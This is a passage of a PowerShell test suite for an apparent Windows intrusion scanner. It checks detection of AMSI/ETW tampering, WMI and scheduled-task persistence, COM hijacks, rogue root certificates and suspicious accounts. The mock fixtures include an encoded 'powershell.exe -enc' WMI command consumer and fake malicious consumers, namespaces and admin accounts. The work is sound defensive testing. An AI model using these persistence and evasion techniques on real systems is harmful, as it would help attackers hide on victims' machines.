    $goodProfile = Join-Path $profDir "good_profile.ps1"; 'Invoke-Expression (&starship init powershell)' | Set-Content $goodProfile
    function Get-PowerShellProfileCandidates { param([switch]$AllUsers) [PSCustomObject]@{ Name = "bad"; Path = $badProfile; Owner = "u" }; [PSCustomObject]@{ Name = "good"; Path = $goodProfile; Owner = "u" } }
    $script:Findings = [System.Collections.ArrayList]::new()
    try { Invoke-DefenseEvasionChecks *> $null } finally { Remove-Item Function:\Get-PowerShellProfileCandidates; . "$repoRoot\modules\Check-DefenseEvasion.ps1" }
    $profHits = @($script:Findings | Where-Object { $_.RuleId -eq "AIH-DE-PS-PROFILE" -and "$($_.Key)" -like "$profDir*" })
    Assert-True ($profHits.Count -eq 1 -and $profHits[0].Key -eq $badProfile) "An injected download cradle in a profile is reported; a prompt-tool init line is not" (($profHits | ForEach-Object Key) -join ", ")

    Write-TestHeader "AMSI And ETW Tampering"
    $amsiProvidersKey = "HKLM:\SOFTWARE\Microsoft\AMSI\Providers"
    $autologgerKey = "HKLM:\SYSTEM\CurrentControlSet\Control\WMI\Autologger"
    function Get-ChildItem {
        [CmdletBinding()] param([Parameter(Position = 0)][string[]]$Path, [string[]]$LiteralPath, [string]$Filter, [switch]$Directory, [switch]$File, [switch]$Recurse, [switch]$Force)
        if ("$Path" -eq $amsiProvidersKey) { return $script:MockAmsiProviders }
        Microsoft.PowerShell.Management\Get-ChildItem @PSBoundParameters
    }
    function Get-ItemProperty {
        [CmdletBinding()] param([Parameter(Position = 0)][string[]]$Path, [Parameter(Position = 1)][string[]]$Name)
        $mockKey = "$Path|$Name"
        if ($script:MockRegistry.ContainsKey($mockKey)) {
            if ($null -ne $script:MockRegistry[$mockKey]) { [PSCustomObject]@{ "$Name" = $script:MockRegistry[$mockKey] } }
            return
        }
        Microsoft.PowerShell.Management\Get-ItemProperty @PSBoundParameters
    }
    function Get-FileSignature { param([string]$FilePath) [PSCustomObject]@{ Status = $(if ($FilePath -like "*\amsi.dll") { $script:MockAmsiSignature } else { "Valid" }) } }
    $amsiEtwRules = @("AIH-DE-AMSI-NO-PROVIDERS", "AIH-DE-AMSI-DISABLED", "AIH-DE-AMSI-DLL-SIGNATURE", "AIH-DE-ETW-SECURITY-AUTOLOGGER", "AIH-DE-ETW-AUTOLOGGER")
    $amsiEtwRun = {
        param([object[]]$Providers, $AmsiEnable, [int]$SecurityStart, [int]$SystemStart, [string]$AmsiSignature)
        $script:MockAmsiProviders = $Providers
        $script:MockAmsiSignature = $AmsiSignature
        $script:MockRegistry = @{
            "HKLM:\SOFTWARE\Microsoft\Windows Script\Settings|AmsiEnable" = $AmsiEnable
            "$autologgerKey\EventLog-Security|Start"                     = $SecurityStart
            "$autologgerKey\EventLog-Application|Start"                  = 1
            "$autologgerKey\EventLog-System|Start"                       = $SystemStart
        }
        $script:Findings = [System.Collections.ArrayList]::new()
        Invoke-DefenseEvasionChecks *> $null
        @($script:Findings | Where-Object { $_.RuleId -in $amsiEtwRules } | ForEach-Object { "$($_.RuleId)|$($_.Key)|$($_.Severity)" } | Sort-Object)
    }
    $tampered = & $amsiEtwRun -Providers @() -AmsiEnable 0 -SecurityStart 0 -SystemStart 0 -AmsiSignature "HashMismatch"
    $tamperedExpected = @("AIH-DE-AMSI-DISABLED||CRITICAL", "AIH-DE-AMSI-DLL-SIGNATURE||CRITICAL", "AIH-DE-AMSI-NO-PROVIDERS||CRITICAL", "AIH-DE-ETW-AUTOLOGGER|EventLog-System|WARNING", "AIH-DE-ETW-SECURITY-AUTOLOGGER||CRITICAL") | Sort-Object
    Assert-True (($tampered -join ",") -eq ($tamperedExpected -join ",")) "No AMSI providers, AmsiEnable=0, an unsigned amsi.dll and disabled Security and System ETW autologgers are each reported once" ($tampered -join ", ")
    $clean = & $amsiEtwRun -Providers @([PSCustomObject]@{ PSChildName = "{2781761E-28E0-4109-99FE-B9D127C57AFE}" }) -AmsiEnable $null -SecurityStart 1 -SystemStart 1 -AmsiSignature "Valid"
    Assert-True ($clean.Count -eq 0) "A registered AMSI provider, no AmsiEnable value, a signed amsi.dll and running autologgers raise none of these findings" ($clean -join ", ")

    Write-TestHeader "Unknown Root CA"
    $machineRootStore = New-Object System.Security.Cryptography.X509Certificates.X509Store("Root", "LocalMachine")
    $machineRootStore.Open("ReadOnly")
    $machineRoots = @($machineRootStore.Certificates | ForEach-Object Thumbprint | Sort-Object -Unique)
    $machineRootStore.Close()
    if ($machineRoots.Count -ge 3) {
        # The machine's own roots, with one treated as unknown and one as deployed by policy
        $unknownRoot = $machineRoots[0]; $policyRoot = $machineRoots[1]
        $knownRoots = @{}
        foreach ($t in $machineRoots) { if ($t -notin @($unknownRoot, $policyRoot)) { $knownRoots[$t] = "Store" } }
        $script:MockTrustedRoots = [PSCustomObject]@{ Thumbprints = $knownRoots; PolicyThumbprints = @{ $policyRoot = "GroupPolicy" }; FromCtl = $true; CtlProblem = $null }
        function Get-TrustedRootThumbprints { $script:MockTrustedRoots }
        $script:Findings = [System.Collections.ArrayList]::new()
        Invoke-DefenseEvasionChecks *> $null
        $rootHits = @($script:Findings | Where-Object { $_.RuleId -in @("AIH-DE-UNKNOWN-ROOT-CA", "AIH-DE-POLICY-ROOT-CA") } | ForEach-Object { "$($_.RuleId)=$($_.Key)" } | Sort-Object)
        $rootExpected = @("AIH-DE-POLICY-ROOT-CA=$policyRoot", "AIH-DE-UNKNOWN-ROOT-CA=$unknownRoot") | Sort-Object
        Assert-True (($rootHits -join ",") -eq ($rootExpected -join ",")) "A machine root that is not on the trusted list is reported as unknown, a policy root as deployed by policy, and known roots not at all" ($rootHits -join ", ")
    } else {
        Write-Host "  [SKIP] Fewer than three machine root certificates" -ForegroundColor Yellow
    }

    Write-TestHeader "WMI Persistence"
    function Get-CimInstance {
        [CmdletBinding()] param([Parameter(Position = 0)][string]$ClassName, [string]$Namespace)
        if ($Namespace -eq "root" -and $ClassName -eq "__Namespace") { return @("subscription", "cimv2", "default", "EvilNs") | ForEach-Object { [PSCustomObject]@{ Name = $_ } } }
        if ($Namespace -ne "root\subscription") { return }
        switch ($ClassName) {
            "__FilterToConsumerBinding" {
                [PSCustomObject]@{ Filter = '__EventFilter.Name="SCM Event Log Filter"'; Consumer = 'NTEventLogEventConsumer.Name="SCM Event Log Consumer"' }
                [PSCustomObject]@{ Filter = '__EventFilter.Name="Evil Filter"'; Consumer = 'CommandLineEventConsumer.Name="EvilCmd"' }
            }
            "CommandLineEventConsumer" { [PSCustomObject]@{ Name = "EvilCmd"; CommandLineTemplate = "powershell.exe -enc AAAA" } }
            "ActiveScriptEventConsumer" { [PSCustomObject]@{ Name = "EvilScript"; ScriptingEngine = "VBScript" } }
        }
    }
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:CheckErrors = [System.Collections.ArrayList]::new()
    Test-WmiPersistence *> $null
    $wmiHits = @($script:Findings | Where-Object { $_.RuleId -like "AIH-FS-WMI-*" } | ForEach-Object { "$($_.RuleId)=$($_.Key)=$($_.Severity)" } | Sort-Object)
    $wmiExpected = @(
        'AIH-FS-WMI-BINDING=root\subscription|__EventFilter.Name="Evil Filter"|CommandLineEventConsumer.Name="EvilCmd"=CRITICAL',
        'AIH-FS-WMI-COMMANDLINE-CONSUMER=root\subscription|EvilCmd=CRITICAL',
        'AIH-FS-WMI-NAMESPACE=root\EvilNs=WARNING',
        'AIH-FS-WMI-SCRIPT-CONSUMER=root\subscription|EvilScript=CRITICAL'
    ) | Sort-Object
    Assert-True (($wmiHits -join ",") -eq ($wmiExpected -join ",") -and $script:CheckErrors.Count -eq 0) "WMI command-line and script consumers, a non-default binding and a non-standard namespace are reported; the default SCM binding is not" ($wmiHits -join ", ")
    function Get-CimInstance { [CmdletBinding()] param([Parameter(Position = 0)][string]$ClassName, [string]$Namespace) throw [System.UnauthorizedAccessException]::new("Access denied") }
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:CheckErrors = [System.Collections.ArrayList]::new()
    Test-WmiPersistence *> $null
    $wmiErrors = @($script:CheckErrors | ForEach-Object { "$($_.Check): $($_.Reason)" })
    Assert-True ($wmiErrors.Count -eq 3 -and @($wmiErrors | Where-Object { $_ -like "*access denied*" }).Count -eq 3 -and @($script:Findings | Where-Object { $_.RuleId -like "AIH-FS-WMI-*" }).Count -eq 0) "Denied WMI queries are recorded as checks that could not run, not as a clean result" ($wmiErrors -join " | ")

    Write-TestHeader "Hidden And Ghost Scheduled Tasks"
    $taskTree = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree"
    # TaskCache\Tree: \Visible and \Hidden have an SD, \Ghost has none, \Folder is a folder holding \Folder\Deep
    $script:MockTaskTree = @{ $taskTree = @("Visible", "Hidden", "Ghost", "Folder"); "mock:\Tree\Folder" = @("Deep") }
    $script:MockTaskValues = @{
        "mock:\Tree\Visible"     = @{ Id = "{11111111-0000-0000-0000-000000000001}"; SD = [byte[]](1, 0) }
        "mock:\Tree\Hidden"      = @{ Id = "{11111111-0000-0000-0000-000000000002}"; SD = [byte[]](1, 0) }
        "mock:\Tree\Ghost"       = @{ Id = "{11111111-0000-0000-0000-000000000003}" }
        "mock:\Tree\Folder"      = @{}
        "mock:\Tree\Folder\Deep" = @{ Id = "{11111111-0000-0000-0000-000000000004}"; SD = [byte[]](1, 0) }
    }
    function Test-Path {
        [CmdletBinding()] param([Parameter(Position = 0)][string[]]$Path, [string[]]$LiteralPath, $PathType)
        if ("$Path" -eq $taskTree) { return $true }
        Microsoft.PowerShell.Management\Test-Path @PSBoundParameters
    }
    function Get-ChildItem {
        [CmdletBinding()] param([Parameter(Position = 0)][string[]]$Path)
        foreach ($childName in @($script:MockTaskTree["$Path"])) {
            if (-not $childName) { continue }
            [PSCustomObject]@{ PSChildName = $childName; PSPath = $(if ("$Path" -eq $taskTree) { "mock:\Tree\$childName" } else { "$Path\$childName" }) }
        }
    }
    function Get-ItemProperty {
        [CmdletBinding()] param([Parameter(Position = 0)][string[]]$Path, [string[]]$Name)
        $values = $script:MockTaskValues["$Path"]
        if ($values -and $values.ContainsKey("$Name")) { [PSCustomObject]@{ "$Name" = $values["$Name"] } }
    }
    function Get-ScheduledTask { [CmdletBinding()] param() [PSCustomObject]@{ TaskPath = "\"; TaskName = "VISIBLE" } }
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:CheckErrors = [System.Collections.ArrayList]::new()
    Test-GhostScheduledTask *> $null
    $taskHits = @($script:Findings | ForEach-Object { "$($_.RuleId)=$($_.Key)=$($_.Severity)" } | Sort-Object)
    $taskExpected = @("AIH-FS-GHOST-TASK=\Ghost=CRITICAL", "AIH-FS-HIDDEN-TASK=\Folder\Deep=WARNING", "AIH-FS-HIDDEN-TASK=\Ghost=WARNING", "AIH-FS-HIDDEN-TASK=\Hidden=WARNING") | Sort-Object
    Assert-True (($taskHits -join ",") -eq ($taskExpected -join ",") -and $script:CheckErrors.Count -eq 0) "A registry task without an SD is a ghost task, tasks Get-ScheduledTask does not return are hidden (in subfolders too), a visible task is neither" ($taskHits -join ", ")
    function Get-ScheduledTask { [CmdletBinding()] param() throw "Access is denied." }
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:CheckErrors = [System.Collections.ArrayList]::new()
    Test-GhostScheduledTask *> $null
    $taskHits = @($script:Findings | ForEach-Object { "$($_.RuleId)=$($_.Key)" })
    Assert-True (($taskHits -join ",") -eq "AIH-FS-GHOST-TASK=\Ghost" -and @($script:CheckErrors | Where-Object { $_.Check -eq "Hidden scheduled tasks" }).Count -eq 1) "When Get-ScheduledTask fails, ghost tasks are still reported and the hidden-task check is recorded as not run" ("$($taskHits -join ', '); errors: $(@($script:CheckErrors | ForEach-Object Check) -join ', ')")

    Write-TestHeader "Finding IDs And Map"
    $fidKey = 'HKCU:\...\Run|updchk'
    $fid1 = Get-FindingId -RuleId "AIH-FS-AUTORUN" -Key $fidKey -Title "t"
    Assert-True ($fid1 -cmatch '^[0-9a-f]{8}$' -and $fid1 -eq (Get-FindingId -RuleId "AIH-FS-AUTORUN" -Key $fidKey -Title "other title") -and $fid1 -ne (Get-FindingId -RuleId "AIH-FS-AUTORUN" -Key 'HKCU:\...\Run|other' -Title "t")) "Get-FindingId is 8 lower-case hex characters, stable, and depends on the key" $fid1
    $fidNoKey = Get-FindingId -RuleId "AIH-X" -Key "" -Title "Some Title"
    Assert-True ($fidNoKey -eq (Get-FindingId -RuleId "AIH-X" -Key "" -Title "Some Title") -and $fidNoKey -ne (Get-FindingId -RuleId "AIH-X" -Key "" -Title "Another Title")) "Without a key the title identifies the finding"
    $fidSha = [System.Security.Cryptography.SHA256]::Create()
    $fidExpected = (($fidSha.ComputeHash([System.Text.Encoding]::UTF8.GetBytes("AIH-FS-AUTORUN" + [char]0 + $fidKey)) | ForEach-Object { $_.ToString("x2") }) -join "").Substring(0, 8)
    $fidSha.Dispose()
    Assert-True ($fid1 -eq $fidExpected) "Get-FindingId is SHA-256 over RuleId, NUL and the key" "$fid1 vs $fidExpected"

    $savedFidConfig = $script:Config
    $script:Config = @{ Suppressions = @() }
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:FindingTargets = @{}
    $script:FindingIndex = @{}
    $script:RedactMode = $true
    $script:RedactMap = [ordered]@{ "analyst" = "REDACTED-USER" }
    Add-Finding -Severity "WARNING" -Category "FileSystem" -RuleId "AIH-X" -Key "C:\Users\analyst\a.exe" -Title "T" -Description "d" -Target @{ Path = "C:\Users\analyst\a.exe" } *> $null
    $script:RedactMode = $false
    $script:RedactMap = @{}
    $realId = Get-FindingId -RuleId "AIH-X" -Key "C:\Users\analyst\a.exe" -Title "T"
    $fidF = $script:Findings[0]
    Assert-True ($fidF.Key -eq "C:\Users\REDACTED-USER\a.exe" -and $fidF.FindingId -eq $realId -and -not ($fidF.PSObject.Properties.Name -contains "Target")) "A masked finding keeps a masked key, an ID from the real key, and no Target property" "$($fidF.Key) $($fidF.FindingId)"
    Assert-True ($script:FindingTargets[$realId].Path -eq "C:\Users\analyst\a.exe") "The real target is kept in FindingTargets by FindingId"

    # A forced collision: both inputs hash to the same first 8 characters
    function Get-FindingHash { param([string]$Text) if ($Text -like "*collide-A*") { "deadbeef" + ("a" * 56) } elseif ($Text -like "*collide-B*") { "deadbeef" + ("b" * 56) } else { "0123abcd" + ("c" * 56) } }
    $script:Findings = [System.Collections.ArrayList]::new()
    $script:FindingTargets = @{}
    $script:FindingIndex = @{}
    Add-Finding -Severity "INFO" -Category "C" -RuleId "AIH-X" -Key "collide-A" -Title "A" -Description "d" -Target @{ N = "A" } *> $null
    Add-Finding -Severity "INFO" -Category "C" -RuleId "AIH-X" -Key "collide-B" -Title "B" -Description "d" -Target @{ N = "B" } *> $null
    $cIds = @($script:Findings | ForEach-Object { $_.FindingId })
    Assert-True ($cIds.Count -eq 2 -and $cIds[0] -eq "deadbeef" + "aaaa" -and $cIds[1] -eq "deadbeef" + "bbbb") "Two findings that share 8 characters both get 12-character IDs" ($cIds -join ", ")
    Assert-True ($script:FindingTargets["deadbeefaaaa"].N -eq "A" -and $script:FindingTargets["deadbeefbbbb"].N -eq "B" -and $script:FindingTargets.Count -eq 2 -and $script:FindingIndex.Count -eq 2) "Targets follow the extended IDs" ($script:FindingTargets.Keys -join ", ")
    Add-Finding -Severity "INFO" -Category "C" -RuleId "AIH-X" -Key "collide-A" -Title "A" -Description "d" *> $null
    Assert-True ($script:FindingIndex.Count -eq 2) "The same item reported again does not count as a collision"
    Remove-Item Function:\Get-FindingHash
    . "$repoRoot\lib\Helpers.ps1"

    $mapTest = Join-Path $testTempDir "unit_findings.map.json"
    $script:FindingTargets = @{}
    $script:FindingIndex = @{}
    $script:Findings = [System.Collections.ArrayList]::new()
    Add-Finding -Severity "INFO" -Category "C" -RuleId "AIH-X" -Key "C:\Users\analyst\b.exe" -Title "T2" -Description "d" -Target @{ Path = "C:\Users\analyst\b.exe" } *> $null
    Write-FindingMap -Path $mapTest
    $mapBytes = [System.IO.File]::ReadAllBytes($mapTest)
    $mapObj = @([System.Text.Encoding]::UTF8.GetString($mapBytes) | ConvertFrom-Json)
    Assert-True ($mapObj.Count -eq 1 -and $mapObj[0].Key -eq "C:\Users\analyst\b.exe" -and $mapObj[0].Title -eq "T2" -and $mapObj[0].Target.Path -eq "C:\Users\analyst\b.exe" -and $mapObj[0].FindingId -eq $script:Findings[0].FindingId -and -not ($mapBytes[0] -eq 0xEF)) "Write-FindingMap writes UTF-8 without BOM with the real key, title and target"
    $script:Findings = $null
    $script:FindingTargets = @{}
    $script:FindingIndex = @{}
    $script:Config = $savedFidConfig

    Write-TestHeader "Known Updater Tasks"
    $script:MockTasks = @(
        [PSCustomObject]@{ TaskName = "discord"; TaskPath = "\"; State = "Ready"; Principal = [PSCustomObject]@{ UserId = "u" }; Actions = @([PSCustomObject]@{ Execute = "C:\Users\u\AppData\Local\Discord\Update.exe"; Arguments = "--processStart Discord.exe" }) }
        [PSCustomObject]@{ TaskName = "argname"; TaskPath = "\"; State = "Ready"; Principal = [PSCustomObject]@{ UserId = "u" }; Actions = @([PSCustomObject]@{ Execute = "C:\Users\u\AppData\Local\Temp\a.exe"; Arguments = "C:\x\Discord\Update.exe" }) }
        [PSCustomObject]@{ TaskName = "tempupdater"; TaskPath = "\"; State = "Ready"; Principal = [PSCustomObject]@{ UserId = "u" }; Actions = @([PSCustomObject]@{ Execute = "C:\Users\u\AppData\Local\Temp\Update.exe"; Arguments = "--processStart a.exe" }) }
    )
    function Get-ScheduledTask { [CmdletBinding()] param() $script:MockTasks }
    function Get-FileSignature { param([string]$FilePath) [PSCustomObject]@{ Status = "Valid"; SignerCertificate = $null } }
    $script:Findings = [System.Collections.ArrayList]::new()
    try { Test-ScheduledTask *> $null } finally { Remove-Item Function:\Get-ScheduledTask, Function:\Get-FileSignature }
    $taskKeys = @($script:Findings | Where-Object { $_.RuleId -eq "AIH-FS-SCHEDULED-TASK" } | ForEach-Object Key)
    Assert-True ($taskKeys -notcontains "\discord" -and $taskKeys -contains "\argname" -and $taskKeys -contains "\tempupdater") "Signed updaters in their install folder are skipped; the allow-list looks only at the executable path, and not in temp folders" ($taskKeys -join ", ")

    Write-TestHeader "COM Server Paths"
    $script:ComSigCalls = 0
    function Get-ChildItem { [CmdletBinding()] param([Parameter(Position = 0)]$Path) if ("$Path" -like "HKCU:*CLSID") { [PSCustomObject]@{ PSPath = "mock:clsid"; PSChildName = "{00000000-AAAA-0000-0000-000000000001}" } } }
    function Get-ItemProperty { [CmdletBinding()] param([Parameter(Position = 0)]$Path) if ("$Path" -like "mock:clsid*") { [PSCustomObject]@{ "(default)" = "%SystemRoot%\System32\..\Tasks\x.dll" } } }
    function Test-Path { param([Parameter(Position = 0)]$Path) $true }
    function Get-FileSignature { param([string]$FilePath) $script:ComSigCalls++; [PSCustomObject]@{ Status = "NotSigned"; SignerCertificate = $null } }
    $script:Findings = [System.Collections.ArrayList]::new()
    try { Test-ComHijacking *> $null } finally { Remove-Item Function:\Get-ChildItem, Function:\Get-ItemProperty, Function:\Test-Path, Function:\Get-FileSignature }
    $comHits = @($script:Findings | Where-Object { $_.RuleId -eq "AIH-FS-COM-HIJACK" })
    Assert-True ($comHits.Count -eq 1 -and $script:ComSigCalls -eq 1 -and $comHits[0].Description -match [regex]::Escape((Join-Path $env:SystemRoot "Tasks\x.dll"))) "A user COM server path is normalised and signature-checked unless it is directly in System32 or SysWOW64"

    Write-TestHeader "Whitelisted Names Outside System Folders"
    function Get-CimInstance { [CmdletBinding()] param([Parameter(Position = 0)][string]$ClassName)
        if ($ClassName -eq "Win32_Process") { [PSCustomObject]@{ ProcessId = 50; ParentProcessId = 1; Name = "svchost.exe"; ExecutablePath = "C:\Users\Public\svchost.exe"; CommandLine = "x"; CreationDate = (Get-Date) } } }
    function Get-FileSignature { param([string]$FilePath) [PSCustomObject]@{ Status = "NotSigned"; SignerCertificate = $null } }
    function Get-FileVersionInfo { param([string]$FilePath) $null }
    . "$repoRoot\modules\Check-Processes.ps1"
    $script:Findings = [System.Collections.ArrayList]::new()
    try { Invoke-ProcessesChecks *> $null } finally { Remove-Item Function:\Get-CimInstance, Function:\Get-FileSignature, Function:\Get-FileVersionInfo }
    Assert-True (@($script:Findings | Where-Object { $_.RuleId -eq "AIH-PROC-UNSIGNED" -and $_.Key -eq "C:\Users\Public\svchost.exe" }).Count -eq 1) "A process with a whitelisted name is still checked when it runs outside the Windows and Program Files folders"
    . "$repoRoot\lib\Helpers.ps1"

    Write-TestHeader "Temp Folder Names Are Not Trusted"
    $wsRoot = Join-Path $testTempDir "ws local"
    New-Item -ItemType Directory -Path (Join-Path $wsRoot "Temp\WindowsApps") -Force | Out-Null
    Set-Content (Join-Path $wsRoot "Temp\WindowsApps\run.ps1") "Write-Output 1"
    $savedTemp = $env:TEMP; $savedLocal = $env:LOCALAPPDATA
    try {
        $env:TEMP = Join-Path $wsRoot "Temp"; $env:LOCALAPPDATA = $wsRoot
        $script:Findings = [System.Collections.ArrayList]::new()
        Test-TempFile *> $null
    } finally { $env:TEMP = $savedTemp; $env:LOCALAPPDATA = $savedLocal }
    Assert-True (@($script:Findings | Where-Object { "$($_.Key)" -like "*WindowsApps\run.ps1" }).Count -eq 1) "A script in temp is reported whatever its folder is called"

    Write-TestHeader "Temp Scan Depth"
    $deepRoot = Join-Path $testTempDir "deep local"
    $deepDir = Join-Path $deepRoot "Temp\a\b\c\d"
    New-Item -ItemType Directory -Path $deepDir -Force | Out-Null
    Set-Content (Join-Path $deepDir "nested.ps1") "Write-Output 1"
    $savedTemp = $env:TEMP; $savedLocal = $env:LOCALAPPDATA
    try {
        $env:TEMP = Join-Path $deepRoot "Temp"; $env:LOCALAPPDATA = $deepRoot
        $script:Findings = [System.Collections.ArrayList]::new()
        Test-TempFile *> $null
    } finally { $env:TEMP = $savedTemp; $env:LOCALAPPDATA = $savedLocal }
    Assert-True (@($script:Findings | Where-Object { "$($_.Key)" -like "*nested.ps1" }).Count -eq 1) "Temp files are found however deep they are nested"

    Write-TestHeader "Windows On Another Drive"
    function Get-ItemProperty {
        param([Parameter(Position = 0)][string]$Path, [string]$Name)
        if ($Path -like "*\Winlogon") { return [PSCustomObject]@{ Shell = "explorer.exe"; Userinit = "D:\Windows\system32\userinit.exe," } }
        return $null
    }
    $savedRoot = $env:SystemRoot
    try {
        $env:SystemRoot = "D:\Windows"
        $script:Findings = [System.Collections.ArrayList]::new()
        Test-AdvancedPersistence *> $null
    } finally {
        $env:SystemRoot = $savedRoot
        Remove-Item Function:\Get-ItemProperty
    }
    Assert-True (@($script:Findings | Where-Object { $_.RuleId -eq "AIH-FS-WINLOGON-USERINIT" }).Count -eq 0) "Default Userinit on a D: system drive is not flagged" (($script:Findings | ForEach-Object Title) -join ", ")

    Write-TestHeader "Update Host Matching"
    Assert-True ((Test-IsHostInDomains "download.windowsupdate.com" @("windowsupdate.com")) -and (Test-IsHostInDomains "google.com" @("google.com")) -and
                 -not (Test-IsHostInDomains "evilgoogle.com" @("google.com")) -and -not (Test-IsHostInDomains "google.com.example.net" @("google.com")) -and
                 -not (Test-IsHostInDomains "" @("google.com"))) "Update hosts match a domain or its subdomains only, not look-alike names"
    Assert-True (@((Get-DefaultConfig).TrustedIPs).Count -eq 0) "No IP ranges are trusted by default"

    Write-TestHeader "Temp Scan Walks Each Folder Once"
    $fakeLocal = Join-Path $testTempDir "fake local appdata"
    $fakeTemp = Join-Path $fakeLocal "Temp"
    New-Item -ItemType Directory -Path $fakeTemp -Force | Out-Null
    Set-Content -Path (Join-Path $fakeTemp "dropper.ps1") -Value "Write-Output 1"
    $fakeShort = try { (New-Object -ComObject Scripting.FileSystemObject).GetFolder($fakeTemp).ShortPath } catch { $fakeTemp }
    $savedTemp = $env:TEMP; $savedLocal = $env:LOCALAPPDATA
    try {
        $env:TEMP = $fakeShort
        $env:LOCALAPPDATA = $fakeLocal
        $script:Findings = [System.Collections.ArrayList]::new()
        Test-TempFile *> $null
    } finally {
        $env:TEMP = $savedTemp; $env:LOCALAPPDATA = $savedLocal
    }
    $dropperHits = @($script:Findings | Where-Object { "$($_.Key)" -like "*dropper.ps1" })
    Assert-True ($dropperHits.Count -eq 1) "A file in TEMP is reported once when TEMP is the 8.3 form of LOCALAPPDATA\Temp" "$($dropperHits.Count) findings (TEMP=$fakeShort)"

    Write-TestHeader "Accounts Without PasswordLastSet"
    . "$repoRoot\modules\Check-Accounts.ps1"
    # Dot-sourced at the start of each Accounts section: no real users, group members or events
    $quietAccounts = { function Get-LocalUser { }; function Get-WinEvent { }; function Get-LocalGroupMember { } }
    function Get-LocalUser {
        [PSCustomObject]@{ Name = "aaa-test"; Enabled = $true; Description = ""; PasswordLastSet = $null; PasswordRequired = $false; PasswordExpires = $null; LastLogon = $null; UserMayChangePassword = $true }
        [PSCustomObject]@{ Name = "zzz-hidden$"; Enabled = $true; Description = ""; PasswordLastSet = (Get-Date).AddDays(-30); PasswordRequired = $true; PasswordExpires = (Get-Date).AddDays(30); LastLogon = $null; UserMayChangePassword = $true }
    }
    function Get-WinEvent { }
    function Get-LocalGroupMember { }
    $script:Findings = [System.Collections.ArrayList]::new()
    Invoke-AccountsChecks *> $null
    Assert-True (@($script:Findings | Where-Object { $_.Title -eq 'Hidden Account Detected: zzz-hidden$' }).Count -eq 1) "Account without PasswordLastSet does not stop enumeration (later hidden account reported)"
    Assert-True (@($script:Findings | Where-Object { $_.Title -eq 'No Password Set Date: aaa-test' }).Count -eq 1) "Enabled account without PasswordLastSet gets its own finding"

    Write-TestHeader "Admin Group With Unresolvable SIDs"
    function Get-LocalGroupMember { throw "An error (1332) occurred while enumerating the group membership." }
    $adminFallback = @(Get-LocalAdminMember)
    function Get-LocalGroupMember { }
    Assert-True (@($adminFallback | Where-Object { "$($_.SID)" -match '-500$' }).Count -eq 1) "When Get-LocalGroupMember fails, Administrators members are still listed (via ADSI)" (($adminFallback | ForEach-Object { "$($_.ObjectClass) $($_.SID)" }) -join ", ")

    Write-TestHeader "LSA Protection Values"
    Assert-True ((Test-LsaProtectionEnabled 1) -and (Test-LsaProtectionEnabled 2) -and -not (Test-LsaProtectionEnabled 0) -and -not (Test-LsaProtectionEnabled $null)) "RunAsPPL 1 and 2 count as enabled; 0 and missing do not"

    Write-TestHeader "RDP Logon Query"
    . $quietAccounts
    # Mock Get-WinEvent: return RDP events only when the query itself filters LogonType 10.
    function Get-WinEvent {
        param([string]$LogName, [string]$FilterXPath, [hashtable]$FilterHashtable, [int]$MaxEvents)
        if ($LogName -ne 'Security' -or $FilterXPath -notmatch "LogonType'\]='10'") { return }
        foreach ($i in 1..3) {
            $evt = [PSCustomObject]@{ TimeCreated = (Get-Date).AddDays(-$i) }
            $evt | Add-Member -MemberType ScriptMethod -Name ToXml -Value { '<Event><EventData><Data Name="TargetUserName">bob</Data><Data Name="IpAddress">203.0.113.5</Data><Data Name="WorkstationName">X</Data><Data Name="LogonType">10</Data></EventData></Event>' }
            $evt
        }
    }
    $script:Findings = [System.Collections.ArrayList]::new()
    Invoke-AccountsChecks *> $null
    Assert-True (@($script:Findings | Where-Object { $_.Title -eq "RDP Logins Detected: 3 sessions" }).Count -eq 1) "RDP logons are filtered by LogonType in the event log query"

    Write-TestHeader "Admin Group By SID"
    . $quietAccounts
    $mySid = [Security.Principal.WindowsIdentity]::GetCurrent().User.Value
    function Get-LocalGroupMember {
        [PSCustomObject]@{ Name = "MicrosoftAccount\someone@outlook.com"; SID = $mySid; ObjectClass = "User"; PrincipalSource = "MicrosoftAccount" }
        [PSCustomObject]@{ Name = "PC\Administrator"; SID = "S-1-5-21-1-2-3-500"; ObjectClass = "User"; PrincipalSource = "Local" }
        [PSCustomObject]@{ Name = "PC\intruder"; SID = "S-1-5-21-1-2-3-1009"; ObjectClass = "User"; PrincipalSource = "Local" }
    }
    $script:Findings = [System.Collections.ArrayList]::new()
    Invoke-AccountsChecks *> $null
    $unexpectedAdmins = @($script:Findings | Where-Object { $_.Title -like "Unexpected Admin:*" })
    Assert-True ($unexpectedAdmins.Count -eq 1 -and $unexpectedAdmins[0].Title -eq "Unexpected Admin: PC\intruder") "Admin check matches the current user and built-in Administrator by SID" (($unexpectedAdmins | ForEach-Object { $_.Title }) -join "; ")

    Write-TestHeader "Failed Logon Grouping"
    . $quietAccounts
    function Get-WinEvent {
        param([string]$LogName, [string]$FilterXPath, [hashtable]$FilterHashtable, [int]$MaxEvents)
        if ($FilterXPath -notmatch 'EventID=4625\]') { return }
        foreach ($i in 1..12) {
            $evt = [PSCustomObject]@{ TimeCreated = (Get-Date).AddMinutes(-$i) }
            $evt | Add-Member -MemberType ScriptMethod -Name ToXml -Value { '<Event><EventData><Data Name="TargetUserName">bob</Data><Data Name="IpAddress">-</Data><Data Name="LogonType">2</Data><Data Name="SubStatus">0xc000006a</Data></EventData></Event>' }
            $evt
        }
    }
    $script:Findings = [System.Collections.ArrayList]::new()
    Invoke-AccountsChecks *> $null
    Assert-True (@($script:Findings | Where-Object { $_.Title -like "Brute Force:*" }).Count -eq 0 -and
                 @($script:Findings | Where-Object { $_.Title -eq "Failed Logins (24h): 12 attempts" }).Count -eq 1) "Failed logons without a source IP are not reported as brute force"

    Write-TestHeader "Built-In Accounts By RID"
    . $quietAccounts
    function Get-LocalUser {
        [PSCustomObject]@{ Name = "helpdesk"; Enabled = $true; Description = "Default support account"; PasswordLastSet = (Get-Date).AddHours(-2); PasswordRequired = $false; PasswordExpires = $null; SID = [PSCustomObject]@{ Value = "S-1-5-21-1-2-3-1105" } }
